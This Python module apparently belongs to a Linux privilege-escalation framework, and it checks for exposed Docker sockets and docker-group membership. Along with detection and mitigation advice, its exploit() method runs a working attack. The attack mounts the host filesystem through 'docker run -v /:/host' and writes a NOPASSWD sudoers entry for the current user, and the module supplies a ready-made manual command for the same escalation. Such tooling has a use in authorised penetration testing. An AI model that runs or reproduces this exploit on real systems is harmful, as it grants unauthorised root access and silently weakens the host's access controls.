from modules.linux.base import Module
from core.executor import Executor
from utils.logger import Logger
from core.validator import Validator
from typing import Dict, Any

class ContainerRuntime(Module):
    def __init__(self, logger: Logger, executor: Executor, validator: Validator, config: Dict[str, Any], module_name: str, technique_id: int):
        super().__init__(logger, executor, validator, config, module_name, technique_id, "Detects misconfigurations in container runtimes (e.g., Docker) that can lead to privilege escalation.")

    def check(self) -> bool:
        self.logger.info("Checking for container runtime misconfigurations...")
        self.exploitable_findings = []

        # Check for Docker socket exposure
        self.logger.debug("Checking for Docker socket exposure...")
        docker_socket_path = "/var/run/docker.sock"
        if self.validator.validate_path(docker_socket_path):
            permissions_command = f"stat -c '%a %U %G' {docker_socket_path}"
            permissions_output = self.executor.run_command(permissions_command)
            if permissions_output.get("stdout"):
                mode, owner, group = permissions_output["stdout"].strip().split()
                # If the docker.sock is group-writable and the current user is in the docker group, or world-writable
                if (group == "docker" and int(mode[1]) >= 6) or int(mode[2]) >= 6:
                    self.exploitable_findings.append({
                        "type": "Docker Socket Exposure",
                        "description": f"The Docker socket {docker_socket_path} has insecure permissions (mode: {mode}, owner: {owner}, group: {group}). A user with access to this socket can gain root privileges on the host.",
                        "file": docker_socket_path,
                        "permissions": mode,
                        "owner": owner,
                        "group": group,
                        "severity": "Critical"
                    })
                    self.logger.critical(f"Insecure Docker socket permissions: {docker_socket_path}")

        # Check if current user is in the docker group
        self.logger.debug("Checking if current user is in the docker group...")
        groups_command = "groups"
        groups_output = self.executor.run_command(groups_command)
        if groups_output.get("stdout") and "docker" in groups_output["stdout"]:
            self.exploitable_findings.append({
                "type": "User in Docker Group",
                "description": "The current user is a member of the 'docker' group. This allows the user to run Docker commands, which can be used to gain root privileges on the host system.",
                "severity": "Critical"
            })
            self.logger.critical("Current user is in the 'docker' group.")

        self.logger.info("Container runtime misconfiguration check completed.")
        return len(self.exploitable_findings) > 0

    def analyze(self) -> Dict[str, Any]:
        if not self.exploitable_findings:
            return {'exploitable': [], 'ai_context': self._generate_ai_context("No container runtime misconfigurations found.")}
        
        summary = f"Identified {len(self.exploitable_findings)} container runtime misconfigurations. Highest severity: {max([f['severity'] for f in self.exploitable_findings], key=self._severity_to_int) if self.exploitable_findings else 'none'}."
        ai_context = self._generate_ai_context(summary)
        
        return {
            'exploitable': self.exploitable_findings,
            'ai_context': ai_context
        }

    def recommend(self) -> Dict[str, Any]:
        if not self.exploitable_findings:
            return {"action": "None", "reason": "No container runtime misconfigurations found."}
        
        recommendations = ["To mitigate container runtime privilege escalation risks:"]
        for finding in self.exploitable_findings:
            if finding['type'] == "Docker Socket Exposure":
                recommendations.append(f"- Restrict permissions for {finding['file']} to mode 600 and ensure only root owns it.")
            elif finding['type'] == "User in Docker Group":
                recommendations.append(f"- Remove non-essential users from the 'docker' group to prevent unauthorized socket access.")
        
        return self._generate_recommendations(recommendations)

    def exploit(self) -> Dict[str, Any]:
        """Attempt to exploit identified container runtime vulnerabilities"""
        self.logger.info("[ContainerRuntime] Attempting to exploit container runtime vulnerabilities...")
        exploitation_results = []
        exploited_successfully = False

        if not self.exploitable_findings:
            self.logger.info("[ContainerRuntime] No exploitable findings to attempt exploitation.")
            return {'exploited': False, 'details': []}

        for finding in self.exploitable_findings:
            if finding['type'] == "Docker Socket Exposure":
                self.logger.critical(f"[ContainerRuntime] Exploiting insecure Docker socket permissions: {finding['file']}")
                # Attempt to gain root by mounting host filesystem and modifying sudoers
                # Get current username
                whoami_result = self.executor.run_command("whoami")
                current_user = whoami_result.get('stdout', '').strip()

                if not current_user:
                    self.logger.error("[ContainerRuntime] Could not determine current username for Docker exploit.")
                    exploitation_results.append({
                        'type': finding['type'],
                        'description': finding['description'],
                        'success': False,
                        'output': "Could not determine current username.",
                        'manual_command': "Manually exploit Docker socket."
                    })
                    continue

                # Docker command to mount host root and add user to sudoers with NOPASSWD
                # We need to escape the inner quotes for the shell command within docker run
                docker_exploit_command = [
                    "docker", "run", "-v", "/:/host", "--rm", "alpine", "sh", "-c",
                    f"echo \"{current_user} ALL=(ALL) NOPASSWD: ALL\" >> /host/etc/sudoers.d/{current_user}"
                ]

                self.logger.info(f"[ContainerRuntime] Running Docker exploit command: {' '.join(docker_exploit_command)}")
                exploit_result = self.executor.run_command(docker_exploit_command)

                if exploit_result.get('returncode') == 0:
                    self.logger.success(f"[ContainerRuntime] Successfully exploited Docker socket! User '{current_user}' now has NOPASSWD sudo access.")
                    self.logger.critical(f"[ContainerRuntime] To gain root, run: sudo su - {current_user}")
                    exploited_successfully = True
                    exploitation_results.append({
                        'type': finding['type'],
                        'description': finding['description'],
                        'success': True,
                        'output': exploit_result.get('stdout', ''),
                        'manual_command': f"sudo su - {current_user}"
                    })
                else:
                    self.logger.error(f"[ContainerRuntime] Docker exploit failed: {exploit_result.get('stderr', '')}")
                    exploitation_results.append({
                        'type': finding['type'],
                        'description': finding['description'],
                        'success': False,
                        'output': exploit_result.get('stderr', ''),
                        'manual_command': "Manually exploit Docker socket."
                    })

            elif finding['type'] == "User in Docker Group":
                self.logger.warning("[ContainerRuntime] User is in docker group, but no direct automated exploit is performed. Manual action required.")
                exploitation_results.append({
                    'type': finding['type'],
                    'description': finding['description'],
                    'success': False,
                    'output': "User is already in the docker group. Manual commands can be used to gain root.",
                    'manual_command': "docker run -v /:/host --rm alpine sh -c 'echo \"YOUR_USERNAME ALL=(ALL) NOPASSWD: ALL\" >> /host/etc/sudoers.d/YOUR_USERNAME'"
                })

        return {'exploited': exploited_successfully, 'details': exploitation_results}
